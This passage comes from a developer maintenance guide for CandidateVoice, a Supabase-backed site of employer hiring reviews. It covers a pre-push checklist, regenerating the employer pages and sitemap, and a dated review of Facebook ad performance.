- [ ] Does the change affect the submission flow? Test both index.html modal AND submit.html
- [ ] Does the change affect the admin approval flow? Test approve, reject, and edit-approval paths
- [ ] Are any date fields rendered with `new Date()`? If so, append `T00:00:00` for plain date columns
- [ ] Does the change add or modify RLS policies? If so, test both anonymous public access AND admin access
- [ ] Is `const SUPABASE_KEY` declared only once per script block?
- [ ] Is admin.html being pushed to GitHub? (It should never be — it's gitignored)
- [ ] Does the scoring need to change? If so, update the PostgreSQL trigger, not the JavaScript
- [ ] Does the change affect admin.html fetch calls? Supabase calls must be relative `/rest/v1/...` URLs so the fetch wrapper routes them through admin_server.py; never add a key to the page
- [ ] Does the change affect RLS policies? If so, test the anon key path (public submission form, Me Too) AND the service role path (admin approve/reject) separately
- [ ] Does the change add or modify a field on `reviews`/`submissions`? If so, confirm all three touch it: entry.html's edit modal collects it, admin.html's `approveSubmission()` patch object applies it, and `buildSubmissionCard()` displays it for review before approval. See Section 10, notes 17–18.

---

## 16. Recurring Maintenance Tasks

These are the tasks that keep the live site accurate over time. None are one-time. They are listed by how often they come up.

### After every batch of approvals (most important)
- **Regenerate the employer SEO pages.** Run `node generate-employer-pages.js` from the repo root, then `git add employers/`, `git commit -m "Regenerate employer pages"`, `git push`. The static `employers/{slug}.html` pages are frozen snapshots from the last run. The `company.html` rollup reads Supabase live, so any employer with reviews approved since the last regenerate will show stale or missing counts on its static page until you re-run this. This is the single most common drift source on the site. Treat it as the final step of the admin approval routine, not an occasional cleanup.
- After the regenerate adds new employer pages, **resubmit the sitemap to Google Search Console** at https://search.google.com/search-console. The sitemap lives at https://candidatevoice.org/employers/sitemap.xml. New employer pages will not get crawled promptly without this.

### Periodically (every few weeks, or when something looks off)
- **Facebook ad performance — reviewed 2026-07-29, and the conclusion was that the page is not the problem.** Two campaigns had run: "CandidateVoice - 88% Stat Card" (149 landing page views, $0.29 each, $42.94) and "Post: We analyzed 544 real hiring experiences" (180 views, $0.26 each, $47.69) — **$90.63 spent, 329 landing page views, 0 submissions.** Both were optimized for **Landing Page Views**, so Meta correctly bought the cheapest people who would load a page, and "will load a page" selects for almost no intent: median session 12 seconds, 94% zero clicks. **Zero conversions was the arithmetic of the objective, not a failure of the site or the ads.** The Meta Pixel's `Lead` event is installed but was never the optimization target, so Meta had no conversion signal to learn from. **Do not simply switch the objective to Conversions** — those campaigns need roughly 50 conversions/week per ad set to exit the learning phase, and starting from zero they under-deliver badly. Fix the funnel until submissions are non-zero, then switch. Three independent signals agree the *data* is the draw rather than the appeal to contribute: the best-performing ad cited 544 real experiences, the strongest on-site engagement was leaderboard → a specific company's reviews, and the strongest above-the-fold asset is "88% ghosted rate across 422 companies".
- **Things checked and cleared during that review, so they don't get re-investigated:** the submit form is not overloaded (20 fields but only 2 required — Employer Name and Outcome — and 7 of 10 dropdowns default to a visible "Skip"); the employer search is above the fold on mobile; hero stats populate rather than showing placeholder dashes; LCP is 1.3s with a 95/100 performance score; zero rage clicks and zero dead clicks. **The page passes every check. The traffic was the problem.**
- **Check the mobile-CTA fix actually moved the needle.** July 2026's hero button + sticky bar (Section 10, note 22) was shipped to fix a near-zero `submit.html` visit rate; check Clarity's top-pages list a few days to a week after traffic accumulates on the new version to confirm `submit.html` sessions and actual submissions went up. If they didn't, the bottleneck is further down the funnel (the form itself, not its discoverability) and needs its own Clarity-driven diagnosis. Setting up a real Clarity funnel (homepage → submit.html → form-submitted) instead of inferring from raw page-view counts would make this check exact rather than approximate — not yet done.
- **Spot-check a static page against its rollup.** Pick any employer, compare the review count on `employers/{slug}.html` against the count on `company.html?name=`. A mismatch means the pages are overdue for a regenerate. A mismatch that survives a regenerate means a name-mismatch instead (two reviews entered under slightly different employer names, e.g. "Ascension" vs "Ascension Health"), which is fixed by correcting the name in admin, not by regenerating.
- **Double-scheme website values — RESOLVED July 2026.** Both forms now strip doubled protocols on input/blur/submit, and existing DB rows were cleaned (see Section 10, note 21). If a `https://https://...` value ever appears again, the frontend dedupe has regressed — check both submit.html and the index.html modal.

### Verify, never assume
- **`submissions.status` default stays `'pending'`.** If edit submissions ever start skipping the pending queue, run `SELECT column_default FROM information_schema.columns WHERE table_name = 'submissions' AND column_name = 'status'` first. See Section 10, note 11.
- **Deployed files use the anon key; admin.html uses the service role key.** If public submit or Me Too breaks, confirm deployed files still use the anon key. If admin reads 401, confirm admin.html uses the service role key. See Section 5.

### Before every push, always
- **Run the local testing protocol in Section 13.** No exceptions, including documentation-only pushes that touch HTML. Note the known false positive: the index.html grid needs live Supabase data, so it will not render locally. Verify the grid on the live site immediately after pushing, and use the local run only to confirm a clean console.

### When the code changes
- **Keep `slugify()` in sync across files.** It exists in both `index.html` and `generate-employer-pages.js` and must stay byte-for-byte identical, or the card name links will point at filenames the generator never wrote. See Section 10, note 15.
- **Update this document.** Per Section 14, any feature, fix, reverted approach, or architectural decision gets recorded here and committed.
